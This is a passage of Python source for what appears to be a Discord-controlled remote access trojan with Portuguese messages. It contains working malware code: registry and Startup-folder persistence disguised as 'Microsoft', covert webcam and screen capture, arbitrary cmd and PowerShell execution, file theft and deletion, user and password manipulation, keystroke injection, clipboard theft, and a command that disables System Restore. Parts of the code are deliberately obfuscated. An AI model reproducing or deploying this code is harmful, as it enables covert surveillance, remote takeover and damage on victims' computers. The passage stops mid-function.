        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, rf"{Softwareabshjdasdbypass}\Microsoft\Windows\{CurrentVersionythuaysbyuagshdbbypass}\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "Microsoft", 0, winreg.REG_SZ, f'"{executable_path}"')
        winreg.CloseKey(key)
        return True
    except Exception as e:
        print(f"[!] Erro ao adicionar ao Registro: {e}")
        return False


def remove_from_startup_registry():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, fr"{Softwareabshjdasdbypass}\Microsoft\Windows\{CurrentVersionythuaysbyuagshdbbypass}\Run", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "Microsoft")
        winreg.CloseKey(key)
        return True
    except FileNotFoundError:
        print("[!] Chave do registro não encontrada.")
        return False
    except Exception as e:
        print(f"[!] Erro ao remover do Registro: {e}")
        return False

@bot.command()
async def remove_from_startup(ctx):
    try:
        if remove_from_startup_registry():
            await ctx.send("```✅ O bot foi removido da inicialização com sucesso!```")
        else:
            await ctx.send("```⚠️ O bot não está na inicialização.```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao remover o bot da inicialização: {e}```")

@bot.command()
async def move_to_startup(ctx):
    try:
        if add_to_startup_registry():
            await ctx.send("```✅ O bot foi adicionado à inicialização com sucesso!```")
        else:
            await ctx.send("```❌ Ocorreu um erro ao adicionar o bot à inicialização.```")
    except Exception as e:
        print(f"[!] Erro ao adicionar à inicialização: {e}")
        try:
            executable_path = get_bot_file_path()
            startup_folder = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
            backup_file = os.path.join(startup_folder, os.path.basename(executable_path))
            shutil.copy(executable_path, backup_file)
            await ctx.send("```✅ O bot foi movido para a inicialização com sucesso (caminho alternativo)!```")
        except Exception as e:
            await ctx.send(f"```❌ Ocorreu um erro ao mover o bot para a inicialização: {e}```")
    
def capturar_webcam():
    try:
        reader = imageio.get_reader('<video0>') 
        frame = reader.get_next_data()
        
        with tempfile.NamedTemporaryFile(suffix='.jpg', delete=False) as temp_image:
            image_path = temp_image.name
            image = Image.fromarray(frame)
            image.save(image_path)

        reader.close()
        return image_path

    except Exception as e:
        return None


@bot.command()
async def ss(ctx):
    try:
        image_path = capturar_webcam()
        if image_path:
            await ctx.send(file=discord.File(image_path))
            os.remove(image_path)
        else:
            await ctx.send("```❌ Ocorreu um erro ao capturar a foto da webcam.```")

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro: {e}```")
        


def capturar_tela():
    try:
        screenshot = ImageGrab.grab()
        with tempfile.NamedTemporaryFile(suffix='.png', delete=False) as temp_image:
            image_path = temp_image.name
            screenshot.save(image_path)
        return image_path
    except Exception as e:
        return None


@bot.command()
async def sc(ctx):
    image_path = capturar_tela()
    if image_path:
        await ctx.send(file=discord.File(image_path))



def gravar_webcam(duracao=10):
    try:
        reader = imageio.get_reader('<video0>')  
        fps = reader.get_meta_data()['fps']

        writer = imageio.get_writer('webcam_gravada.mp4', fps=fps)

        tempo_inicio = time.time()
        while time.time() - tempo_inicio < duracao:
            frame = reader.get_next_data()
            writer.append_data(frame)

        writer.close()
        reader.close()
        return 'webcam_gravada.mp4'

    except Exception as e:
        print(f"Ocorreu um erro: {e}")
        return None

@bot.command()
async def record(ctx):
    await ctx.send("```🤳 Iniciando gravação da webcam por 10 segundos...```")
    video_path = gravar_webcam()

    if video_path:
        await ctx.send("```✅ Gravação concluída! Enviando vídeo...```")
        await ctx.send(file=discord.File(video_path))
        os.remove(video_path)
    else:
        await ctx.send("```❌ Erro ao gravar a webcam.```")



@bot.command()
async def cmd(ctx, *, command: str):
    try:
        process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, shell=True)
        output, error = process.communicate()

        if not output and not error:
            await ctx.send("```⭕ [INFO] Comando executado com sucesso, sem saída.```")
            return

        if len(output) + len(error) > 2000:
            with tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.txt', encoding='utf-8') as temp_file:
                if output:
                    temp_file.write(f"Saída:\n{output.decode('latin1')}\n")
                if error:
                    temp_file.write(f"Erro:\n{error.decode('latin1')}\n")

            await ctx.send(file=discord.File(temp_file.name))
            os.remove(temp_file.name)
        else:
            output_str = output.decode('latin1') if output else ''
            error_str = error.decode('latin1') if error else ''
            await ctx.send(f"```\n{output_str}{error_str}\n```")

    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")



@bot.command()
async def ps1(ctx, *, command: str):
    try:
        ps_command = f"powershell -Command \"{command}\""
        process = subprocess.Popen(ps_command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, shell=True)
        output, error = process.communicate()

        if not output and not error:
            await ctx.send("```⭕ [INFO] Comando executado com sucesso, sem saída.```")
            return

        if len(output) + len(error) > 2000:
            with tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.txt', encoding='utf-8') as temp_file:
                if output:
                    temp_file.write(f"Saída:\n{output.decode(errors='ignore')}\n")
                if error:
                    temp_file.write(f"Erro:\n{error.decode(errors='ignore')}\n")

            await ctx.send(file=discord.File(temp_file.name))
            os.remove(temp_file.name)
        else:
            output_str = output.decode(errors='ignore') if output else ''
            error_str = error.decode(errors='ignore') if error else ''
            await ctx.send(f"```powershell\n{output_str}{error_str}\n```")

    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")




@bot.command()
async def ls(ctx):
    try:
        files = os.listdir()
        if not files:
            await ctx.send("```⭕ Nenhum arquivo encontrado.```")
            return

        with tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.txt', encoding='utf-8') as temp_file:
            for file_name in files:
                file_path = os.path.abspath(file_name)
                file_type = "Pasta" if os.path.isdir(file_name) else "Arquivo"
                size = os.path.getsize(file_name)
                modified_time = datetime.datetime.fromtimestamp(os.path.getmtime(file_name)).strftime('%Y-%m-%d %H:%M:%S')
                stat = os.stat(file_name)  
                permissions = oct(stat.st_mode & 0o777)  
                creation_time = datetime.datetime.fromtimestamp(stat.st_ctime).strftime('%Y-%m-%d %H:%M:%S')

                temp_file.write(f"========== {file_name} ==========\n")
                temp_file.write(f"Caminho completo do arquivo: {file_path}\n")
                temp_file.write(f"Tipo de arquivo: {file_type}\n")
                temp_file.write(f"Tamanho de bytes: {size}\n")
                temp_file.write(f"Última vez modificado: {modified_time}\n")
                temp_file.write(f"Criado em: {creation_time}\n")
                temp_file.write(f"Permissões: {permissions}\n\n\n")  

        temp_file_path = temp_file.name

        await ctx.send(file=discord.File(temp_file_path))
        os.remove(temp_file_path)
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")
        print(f'[Error] {e}')






@bot.command()
async def cd(ctx, *, directory: str):
    try:
        os.chdir(directory)
        await ctx.send(f"```📁 Diretório de trabalho alterado para {os.getcwd()}```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def mkdir(ctx, directory: str):
    try:
        if os.path.exists(directory):
            await ctx.send(f"```🧳 O diretório '{directory}' já existe.```")
        else:
            os.mkdir(directory)
            await ctx.send(f"```✅ Diretório '{directory}' criado com sucesso.```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")



@bot.command()
async def rm(ctx, file_or_directory: str):
    try:
        if os.path.isfile(file_or_directory):
            os.remove(file_or_directory)
            await ctx.send(f"```✅ Arquivo {file_or_directory} removido com sucesso.```")
        elif os.path.isdir(file_or_directory):
            shutil.rmtree(file_or_directory)
            await ctx.send(f"```✅ Diretório {file_or_directory} removido com sucesso.```")
        else:
            await ctx.send(f"```⛔ O caminho '{file_or_directory}' não corresponde a um arquivo ou diretório existente.```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def mv(ctx, source: str, destination: str):
    try:
        if os.path.exists(source):
            os.rename(source, destination)
            await ctx.send(f"```✅ Arquivo/Diretório {source} movido para '{destination}' com sucesso.```")
        else:
            await ctx.send(f"```❌ O caminho de origem '{source}' não existe.```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def cp(ctx, source: str, destination: str):
    try:
        if os.path.exists(source):
            shutil.copy(source, destination)
            await ctx.send(f"```✅ Arquivo/Diretório {source} copiado para {destination} com sucesso.```")
        else:
            await ctx.send(f"```❌ O caminho de origem '{source}' não existe.```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def pwd(ctx):
    try:
        current_directory = os.getcwd()
        formatted_directory = current_directory.replace('\\', '/') 
        await ctx.send(f"```📂 Diretório atual: {formatted_directory}```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def shutdown(ctx):
    try:
        subprocess.run(["shutdown", "/s", "/t", "0"], check=True)
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def reboot(ctx):
    try:
        subprocess.run(["shutdown", "/r", "/t", "0"], check=True)
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def ping(ctx):
    try:
        start_time = time.time()
        message = await ctx.send("```Pong! 😉```")
        end_time = time.time()
        latency = (end_time - start_time) * 1000  
        average_latency = 0  

        if hasattr(bot, "latencies"):
            bot.latencies.append(latency)
            average_latency = sum(bot.latencies) / len(bot.latencies)

        if latency < 50:
            ping_message = "🟢 Latência ótima!"
        elif latency < 100:
            ping_message = "🟡 Latência boa."
        elif latency < 200:
            ping_message = "🟠 Latência moderada."
        else:
            ping_message = "🔴 Latência alta! Possível instabilidade."

        await message.edit(content=f"```json\nPong! 🏓\nLatência atual: {int(latency)} ms\nMédia de latência: {int(average_latency)} ms\n{ping_message}```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def ps(ctx):
    try:
        process_list = subprocess.run(["tasklist"], capture_output=True, text=True, check=True)
        process_output = process_list.stdout.splitlines()
        
        if len(process_output) >= 3:
            process_output = process_output[3:]  
            
            formatted_output = []
            for line in process_output:
                line_split = line.split(None, 4)  
                if len(line_split) >= 5:
                    process_name = line_split[0]
                    path = line_split[1]
                    pid = line_split[2]
                    session_name = line_split[3]
                    session_number = line_split[4]
                    formatted_line = f"=====( {process_name} )=====\nProcesso: {process_name}\ncaminho: {path}\nPID: {pid}\nNome da sessão: {session_name}\nNúmero da sessão: {session_number}\n\n"
                    formatted_output.append(formatted_line)

            if formatted_output:
                with tempfile.NamedTemporaryFile(mode='w', delete=False) as temp_file:
                    temp_file.write("".join(formatted_output))

                await ctx.send(file=discord.File(temp_file.name, filename="processos.txt"))
            else:
                await ctx.send("```❌ Nenhum processo em execução.```")
        else:
            await ctx.send("```❌ Nenhum processo em execução.```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot .command ()#line:1
async def kill (OO0OOOOO000OOO0OO ,O00O000000O0OO0OO :str ):#line:2
    try :#line:3
        if not any (O00O000000O0OO0OO .lower ()in O0OOOO000O0O000OO .lower ()for O0OOOO000O0O000OO in subprocess .check_output (["tasklist"],text =True ).splitlines ()):#line:4
            await OO0OOOOO000OOO0OO .send (f"```💫 O processo '{O00O000000O0OO0OO}' não está em execução. Nenhum processo foi encerrado.```")#line:5
            return #line:6
        subprocess .run (["taskkill","/F","/IM",O00O000000O0OO0OO ],check =True )#line:8
        await asyncio .sleep (2 )#line:10
        if any (O00O000000O0OO0OO .lower ()in O000O000000OO00OO .lower ()for O000O000000OO00OO in subprocess .check_output (["tasklist"],text =True ).splitlines ()):#line:12
            await OO0OOOOO000OOO0OO .send (f"```📛 O processo '{O00O000000O0OO0OO}' ainda está em execução.```")#line:13
        else :#line:14
            await OO0OOOOO000OOO0OO .send (f"```✅ Processo '{O00O000000O0OO0OO}' encerrado com sucesso.```")#line:15
    except subprocess .CalledProcessError as OO0OOO00OO00OO00O :#line:16
        await OO0OOOOO000OOO0OO .send (f"```❌ Ocorreu um erro ao encerrar o processo: {OO0OOO00OO00OO00O.stderr}```")#line:17
    except Exception as OO0OOO00OO00OO00O :#line:18
        await OO0OOOOO000OOO0OO .send (f"```[ERROR] {OO0OOO00OO00OO00O}```")


@bot.command()
async def ifconfig(ctx):
    try:
        ifconfig_output = subprocess.run(["ipconfig"], capture_output=True, text=True, check=True, timeout=10)
        
        formatted_blocks = []

        current_block = ""
        for line in ifconfig_output.stdout.splitlines():
            if line.strip().endswith(":"):
                if current_block:
                    formatted_blocks.append(current_block)
                current_block = f"====={line.strip()}=====\n"
            else:
                current_block += line.strip() + "\n"

        if current_block:
            formatted_blocks.append(current_block)

        with tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.txt') as temp_file:
            for block in formatted_blocks:
                temp_file.write(block + "\n\n")

        await ctx.send(file=discord.File(temp_file.name))
        
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Ocorreu um erro ao executar o comando: {e.stderr}```")
    except subprocess.TimeoutExpired:
        await ctx.send("```❌ O comando excedeu o tempo limite de execução.```")
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def netstat(ctx):
    try:
        connections = psutil.net_connections()

        formatted_blocks = []

        for conn in connections:
            connection_info = f"Protocolo: {conn.family.name}\n" \
                              f"Tipo de conexão: {conn.type}\n" \
                              f"Endereço Local: {conn.laddr}\n" \
                              f"Endereço Remoto: {conn.raddr}\n" \
                              f"Estado: {conn.status}\n" \
                              f"PID: {conn.pid}\n"

            if conn.pid:
                try:
                    process = psutil.Process(conn.pid)
                    process_info = f"Nome do processo: {process.name()}\n" \
                                   f"Caminho do processo: {process.exe()}\n" \
                                   f"Usuário: {process.username()}\n" \
                                   f"Tempo de criação: {datetime.datetime.fromtimestamp(process.create_time()).strftime('%Y-%m-%d %H:%M:%S')}\n"
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    process_info = "Nome do processo: [N/A]\n" \
                                   "Caminho do processo: [N/A]\n" \
                                   "Usuário: [N/A]\n" \
                                   "Tempo de criação: [N/A]\n"
            else:
                process_info = "Nome do processo: [N/A]\n" \
                               "Caminho do processo: [N/A]\n" \
                               "Usuário: [N/A]\n" \
                               "Tempo de criação: [N/A]\n"

            formatted_blocks.append(f"====={conn.type}-{conn.status}=====\n{connection_info}{process_info}")

        with tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.txt') as temp_file:
            for block in formatted_blocks:
                temp_file.write(block + "\n\n")

        await ctx.send(file=discord.File(temp_file.name))
        
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot .command ()#line:1
async def useradd (O00O00OO00O0O0OOO ,O0O000OO000OO0O0O :str ):#line:2
    try :#line:3
        O000O00000OOOOOO0 =subprocess .run (["net","user"],capture_output =True ,text =True ,check =True )#line:4
        if O0O000OO000OO0O0O .lower ()in O000O00000OOOOOO0 .stdout .lower ():#line:5
            await O00O00OO00O0O0OOO .send (f"```📛 O usuário {O0O000OO000OO0O0O} já existe.```")#line:6
            return #line:7
        subprocess .run (["net","user",O0O000OO000OO0O0O ,"/add"],check =True )#line:9
        await O00O00OO00O0O0OOO .send (f"```✅ Usuário {O0O000OO000OO0O0O} adicionado com sucesso.```")#line:10
    except subprocess .CalledProcessError as OO00000OO0OOOO0O0 :#line:12
        O0OOO00O000O00OOO =OO00000OO0OOOO0O0 .stderr .strip ()#line:13
        if O0OOO00O000O00OOO :#line:14
            await O00O00OO00O0O0OOO .send (f"```[ERROR] {O0OOO00O000O00OOO}```")#line:15
        else :#line:16
            await O00O00OO00O0O0OOO .send ("```❌ Ocorreu um erro ao adicionar o usuário.```")#line:17
    except Exception as OO00000OO0OOOO0O0 :#line:19
        await O00O00OO00O0O0OOO .send (f"```[ERROR] {OO00000OO0OOOO0O0}```")#line:20
@bot .command ()#line:23
async def userdel (OO0O0O0O0O0O00O00 ,O00O00OOO000O000O :str ):#line:24
    try :#line:25
        O0O0000OO0000O00O =subprocess .run (["net","user"],capture_output =True ,text =True ,check =True )#line:26
        if O00O00OOO000O000O .lower ()not in O0O0000OO0000O00O .stdout .lower ():#line:27
            await OO0O0O0O0O0O00O00 .send (f"```📛 O usuário {O00O00OOO000O000O} não existe.```")#line:28
            return #line:29
        subprocess .run (["net","user",O00O00OOO000O000O ,"/delete"],check =True )#line:31
        await OO0O0O0O0O0O00O00 .send (f"```✅ Usuário {O00O00OOO000O000O} removido com sucesso.```")#line:32
    except subprocess .CalledProcessError as OO0OO0O000O000OO0 :#line:34
        O0O0OOOOO000OO000 =OO0OO0O000O000OO0 .stderr .strip ()#line:35
        if O0O0OOOOO000OO000 :#line:36
            await OO0O0O0O0O0O00O00 .send (f"```[ERROR] {O0O0OOOOO000OO000}```")#line:37
        else :#line:38
            await OO0O0O0O0O0O00O00 .send ("```❌ Ocorreu um erro ao remover o usuário.```")#line:39
    except Exception as OO0OO0O000O000OO0 :#line:41
        await OO0O0O0O0O0O00O00 .send (f"```[ERROR] {OO0OO0O000O000OO0}```")


@bot.command()
async def groupadd(ctx, groupname: str):
    try:
        existing_groups = subprocess.run(["net", "localgroup"], capture_output=True, text=True, check=True)
        if groupname.lower() in existing_groups.stdout.lower():
            await ctx.send(f"```📛 O grupo {groupname} já existe.```")
            return

        subprocess.run(["net", "localgroup", groupname, "/add"], check=True)
        await ctx.send(f"```✅ Grupo {groupname} adicionado com sucesso.```")

    except subprocess.CalledProcessError as e:
        error_message = e.stderr.strip()
        if error_message:
            await ctx.send(f"```[ERROR] {error_message}```")
        else:
            await ctx.send("```❌ Ocorreu um erro ao adicionar o grupo.```")

    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot.command()
async def groupdel(ctx, groupname: str):
    try:
        existing_groups = subprocess.run(["net", "localgroup"], capture_output=True, text=True, check=True)
        if groupname.lower() not in existing_groups.stdout.lower():
            await ctx.send(f"```📛 O grupo {groupname} não existe.```")
            return

        subprocess.run(["net", "localgroup", groupname, "/delete"], check=True)
        await ctx.send(f"```✅ Grupo {groupname} removido com sucesso.```")

    except subprocess.CalledProcessError as e:
        error_message = e.stderr.strip()
        if error_message:
            await ctx.send(f"```[ERROR] {error_message}```")
        else:
            await ctx.send("```❌ Ocorreu um erro ao remover o grupo.```")

    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot .command ()#line:1
async def passwd (O0O000O0OOOOO00O0 ,OO00O0000O0OOO000 :str ,O0000OOOOOOO0000O :str ):#line:2
    try :#line:3
        OOOO00O0O000OO0O0 =subprocess .run (["net","user"],capture_output =True ,text =True ,check =True )#line:4
        if OO00O0000O0OOO000 .lower ()not in OOOO00O0O000OO0O0 .stdout .lower ():#line:5
            await O0O000O0OOOOO00O0 .send (f"```📛 O usuário {OO00O0000O0OOO000} não existe.```")#line:6
            return #line:7
        subprocess .run (["net","user",OO00O0000O0OOO000 ,O0000OOOOOOO0000O ],check =True )#line:9
        await O0O000O0OOOOO00O0 .send (f"```✅ Senha do usuário {OO00O0000O0OOO000} alterada com sucesso.```")#line:10
    except subprocess .CalledProcessError as OO0OO0O00OOO00000 :#line:12
        OO0O0O0OO0O000O0O =OO0OO0O00OOO00000 .stderr .strip ()#line:13
        if OO0O0O0OO0O000O0O :#line:14
            await O0O000O0OOOOO00O0 .send (f"```[ERROR] {OO0O0O0OO0O000O0O}```")#line:15
        else :#line:16
            await O0O000O0OOOOO00O0 .send ("```❌ Ocorreu um erro ao alterar a senha do usuário.```")#line:17
    except Exception as OO0OO0O00OOO00000 :#line:19
        await O0O000O0OOOOO00O0 .send (f"```[ERROR] {OO0OO0O00OOO00000}```")


@bot.command()
async def chmod(ctx, mode: str, file_path: str):
    try:
        if len(mode) != 3 or not all(c in 'rwx-' for c in mode):
            raise ValueError("Modo de permiçao invalido. Use uma combinação de 'r', 'w' e 'x'.")

        if not os.path.exists(file_path):
            raise FileNotFoundError("O arquivo especificado não foi encontrado.")

        permission_map = {
            'r': 'Leitura',
            'w': 'Escrita',
            'x': 'Execução',
            '-': 'Sem permiçao'
        }

        embed = discord.Embed(title="Alteração de Permissões de Arquivo", color=0x00ff00)
        embed.add_field(name="Arquivo", value=file_path, inline=False)
        embed.add_field(name="Permissões", value='\n'.join([f"{permission_map[c]}: {'Permitida' if c in mode else 'Negada'}" for c in 'rwx']), inline=False)

        await ctx.send(embed=embed)
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")


@bot .command ()#line:1
async def service (OOO00O0OO000OOO0O ,O0O0OO00OO0000OOO :str ,OOOO0OOO00OO0OOO0 :str ):#line:2
    try :#line:3
        if O0O0OO00OO0000OOO .lower ()not in ["start","stop","restart"]:#line:4
            await OOO00O0OO000OOO0O .send ("```❌ Ação inválida. As ações válidas são: start, stop, restart.```")#line:5
            return #line:6
        O00O0OOO0O0O00O00 =subprocess .run (["service","--status-all"],capture_output =True ,text =True ,check =True )#line:8
        if OOOO0OOO00OO0OOO0 .lower ()not in O00O0OOO0O0O00O00 .stdout .lower ():#line:9
            await OOO00O0OO000OOO0O .send (f"```❌ O serviço {OOOO0OOO00OO0OOO0} não está disponível no sistema.```")#line:10
            return #line:11
        subprocess .run (["service",OOOO0OOO00OO0OOO0 ,O0O0OO00OO0000OOO ],check =True )#line:13
        await OOO00O0OO000OOO0O .send (f"```✅ Serviço {OOOO0OOO00OO0OOO0} {O0O0OO00OO0000OOO}ado com sucesso.```")#line:14
    except subprocess .CalledProcessError as OO0OOO0O0OO0000O0 :#line:16
        OOOOOOOOO00O0OOOO =OO0OOO0O0OO0000O0 .stderr .strip ()#line:17
        if OOOOOOOOO00O0OOOO :#line:18
            await OOO00O0OO000OOO0O .send (f"```[ERROR] {OOOOOOOOO00O0OOOO}```")#line:19
        else :#line:20
            await OOO00O0OO000OOO0O .send ("```❌ Ocorreu um erro ao executar a ação no serviço.```")#line:21
    except Exception as OO0OOO0O0OO0000O0 :#line:23
        await OOO00O0OO000OOO0O .send (f"```[ERROR] {OO0OOO0O0OO0000O0}```")#line:24
@bot .command ()#line:27
async def status (O0O0O00OO00OOO00O ,OOOOO00OOOO0OOO0O :str ):#line:28
    try :#line:29
        OO00OOO0OO0O000O0 =subprocess .run (["service","--status-all"],capture_output =True ,text =True ,check =True )#line:30
        if OOOOO00OOOO0OOO0O .lower ()not in OO00OOO0OO0O000O0 .stdout .lower ():#line:31
            await O0O0O00OO00OOO00O .send (f"```❌ O serviço {OOOOO00OOOO0OOO0O} não está disponível no sistema.```")#line:32
            return #line:33
        OOO0OO0000O0000O0 =subprocess .run (["service",OOOOO00OOOO0OOO0O ,"status"],capture_output =True ,text =True ,check =True )#line:35
        await O0O0O00OO00OOO00O .send (f"```{OOO0OO0000O0000O0.stdout}```")#line:36
    except subprocess .CalledProcessError as OO0OO0O0OOO00O00O :#line:38
        OOO0O00O0O000OOOO =OO0OO0O0OOO00O00O .stderr .strip ()#line:39
        if OOO0O00O0O000OOOO :#line:40
            await O0O0O00OO00OOO00O .send (f"```[ERROR] {OOO0O00O0O000OOOO}```")#line:41
        else :#line:42
            await O0O0O00OO00OOO00O .send ("```❌ Ocorreu um erro ao obter o status do serviço.```")#line:43
    except Exception as OO0OO0O0OOO00O00O :#line:45
        await O0O0O00OO00OOO00O .send (f"```[ERROR] {OO0OO0O0OOO00O00O}```")#line:46



@bot.command()
async def cat(ctx, file_path: str):
    try:
        with open(file_path, 'r', encoding='utf-8') as file:
            output_text = file.read()

        _, file_extension = os.path.splitext(file_path)
        file_extension = file_extension[1:]  

        chunks = [output_text[i:i+1900] for i in range(0, len(output_text), 1900)] 
        for index, chunk in enumerate(chunks, start=1):
            formatted_chunk = f"```{file_extension}\n{chunk.strip()}\n```"  
            await ctx.send(formatted_chunk)
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")

keyboard_controller = Controller()
key_press_tasks = []

@bot.command()
async def key(ctx, *, keys: str):
    try:
        for key in keys.split('+'):
            keyboard_controller.press(key)
        for key in keys.split('+'):
            keyboard_controller.release(key)
        await ctx.send(f"```✅ Teclas {keys} pressionadas com sucesso!```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao pressionar as teclas: {e}```")

@bot.command()
async def flood_key(ctx, *, keys: str):
    global key_press_tasks
    try:
        task = asyncio.create_task(flood_keys_task(ctx, keys))
        key_press_tasks.append(task)
        await ctx.send(f"```✅ Iniciando flood de teclas {keys}.```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao iniciar o flood de teclas: {e}```")

@bot.command()
async def stop_flood(ctx):
    global key_press_tasks
    for task in key_press_tasks:
        task.cancel()
    key_press_tasks = []
    await ctx.send("```✅ Flood de teclas parado.```")

async def flood_keys_task(ctx, keys: str):
    try:
        while True:
            for key in keys.split('+'):
                keyboard_controller.press(key)
            for key in keys.split('+'):
                keyboard_controller.release(key)
            await asyncio.sleep(0.1)
    except asyncio.CancelledError:
        pass
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao pressionar as teclas: {e}```")

def get_clipboard_history ():#line:1
    O00000OO00O0O00OO =pyperclip .paste ()#line:2
    return O00000OO00O0O00OO .split ('\n')#line:3
@bot .command ()#line:5
async def clipboard (OOO0OOO00OO0000O0 ):#line:6
    try :#line:7
        O00OOO0O0O00OOOOO =get_clipboard_history ()#line:8
        if O00OOO0O0O00OOOOO :#line:9
            O0OO00O00OOO00OO0 ="```📑  Conteúdo da Área de Transferência:\n"#line:10
            for OOOO00O00OOO0O0O0 ,OO0O00O00OO0O00O0 in enumerate (O00OOO0O0O00OOOOO ,start =1 ):#line:11
                O0OO00O00OOO00OO0 +=f"{OOOO00O00OOO0O0O0}. {OO0O00O00OO0O00O0}\n"#line:12
            O0OO00O00OOO00OO0 +="```"#line:13
            await OOO0OOO00OO0000O0 .send (O0OO00O00OOO00OO0 )#line:14
        else :#line:15
            await OOO0OOO00OO0000O0 .send ("```❌ A Área de Transferência está vazia.```")#line:16
    except Exception as O000O000OOOO0OO0O :#line:17
        await OOO0OOO00OO0000O0 .send (f"```📛 [ERROR] {O000O000OOOO0OO0O}```")

@bot .command ()#line:47
async def volume (OO00O0O00O0OO0OO0 ,O00O0O00O0OOO0000 :int ):#line:48
    try :#line:49
        if not 0 <=O00O0O00O0OOO0000 <=100 :#line:50
            raise ValueError ("O nível de volume deve estar entre 0 e 100.")#line:51
        O0O00O0O00O0O0OOO =O00O0O00O0OOO0000 /100.0 #line:54
        O00OOO0000OO0OO0O =AudioUtilities .GetAllSessions ()#line:56
        for O00O00OOO0OOO0OOO in O00OOO0000OO0OO0O :#line:57
            O00OO000O00O00OOO =O00O00OOO0OOO0OOO ._ctl .QueryInterface (ISimpleAudioVolume )#line:58
            O00OO000O00O00OOO .SetMasterVolume (O0O00O0O00O0O0OOO ,None )#line:59
        await OO00O0O00O0OO0OO0 .send (f"```✅ Volume ajustado para {O00O0O00O0OOO0000}%```")#line:61
    except Exception as O000OO00O0O0O00O0 :#line:62
        await OO00O0O00O0OO0OO0 .send (f"```❌ Ocorreu um erro ao ajustar o volume: {O000OO00O0O0O00O0}```")



@bot .command ()#line:1
async def set_wpp (OO000O00OO0000O00 ,OO00O00O0OO0O0000 :str ):#line:2
    try :#line:3
        O0OOOO0OO00O00OOO =requests .get (OO00O00O0OO0O0000 )#line:4
        if O0OOOO0OO00O00OOO .status_code ==200 :#line:5
            OO00O000O0OO000OO =os .path .join (Path .home (),'AppData','Local','Temp','wallpaper.jpg')#line:6
            with open (OO00O000O0OO000OO ,'wb')as O0000O00000O0OOOO :#line:7
                O0000O00000O0OOOO .write (O0OOOO0OO00O00OOO .content )#line:8
        else :#line:9
            await OO000O00OO0000O00 .send (f"```✅ Erro ao baixar a imagem. Status: {O0OOOO0OO00O00OOO.status_code}```")#line:10
            return #line:11
    except Exception as OO0OO000OO0000OOO :#line:12
        await OO000O00OO0000O00 .send (f"```❌ Erro ao baixar a imagem: {OO0OO000OO0000OOO}```")#line:13
        return #line:14
    try :#line:16
        OOOOOOO0OO000OOOO =OO00O000O0OO000OO #line:17
        O00O000OO0OOO0OO0 =20 #line:19
        windll .user32 .SystemParametersInfoW (O00O000OO0OOO0OO0 ,0 ,OOOOOOO0OO000OOOO ,3 )#line:20
        await OO000O00OO0000O00 .send ("```✅ Papel de parede alterado com sucesso.```")#line:22
    except Exception as OO0OO000OO0000OOO :#line:23
        await OO000O00OO0000O00 .send (f"```❌ Erro ao definir o papel de parede: {OO0OO000OO0000OOO}```")#line:24

@bot .command ()#line:26
async def check_admin (O0000OOO0O00O0O0O ):#line:27
    try :#line:28
        if ctypes .windll .shell32 .IsUserAnAdmin ():#line:29
            await O0000OOO0O00O0O0O .send ("```👑 O bot foi iniciado como administrador.```")#line:30
        else :#line:31
            await O0000OOO0O00O0O0O .send ("```🩸 O bot não foi iniciado como administrador.```")#line:32
    except Exception as OO0O000OOOOO0O00O :#line:33
        await O0000OOO0O00O0O0O .send (f"```💔 Ocorreu um erro ao verificar as permissões: {OO0O000OOOOO0O00O}```")



@bot.command()
async def create_pr(ctx):
    try:
        result = subprocess.run(
            ['wmic', 'exe', '/Namespace:\\root\\default', 'Path', 'SystemRestore', 'Call', 'CreateRestorePoint', '"MyRestorePoint"', '100', '100'],
            check=True, capture_output=True, text=True
        )
        await ctx.send("```✅ Ponto de restauração criado com sucesso.```")
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Erro ao criar ponto de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao criar ponto de restauração: {e}```")

@bot.command()
async def pr_off(ctx):
    try:
        result = subprocess.run(
            ['reg', 'add', 'HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\SystemRestore', '/v', 'DisableSR', '/t', 'REG_DWORD', '/d', '1', '/f'],
            check=True, capture_output=True, text=True
        )
        await ctx.send("```✅ Pontos de restauração desativados com sucesso.```")
    except subprocess.CalledProcessError as e:
